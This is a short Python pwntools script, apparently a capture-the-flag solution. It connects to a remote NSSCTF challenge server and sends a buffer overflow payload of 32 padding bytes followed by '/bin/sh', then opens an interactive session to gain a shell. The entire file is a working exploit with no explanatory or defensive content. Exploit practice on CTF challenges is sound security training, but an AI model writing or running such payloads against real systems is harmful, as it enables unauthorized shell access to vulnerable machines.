from pwn import *

context(arch = 'i386', os = 'linux', log_level = 'debug')

p = remote('node5.anna.nssctf.cn', '23630')

# payload = flat(b'a' * (0x10 + 4) + b'/bin/sh\x00')
payload = flat(b'a' * (32) + b'/bin/sh\x00')

p.sendline(payload)
p.interactive()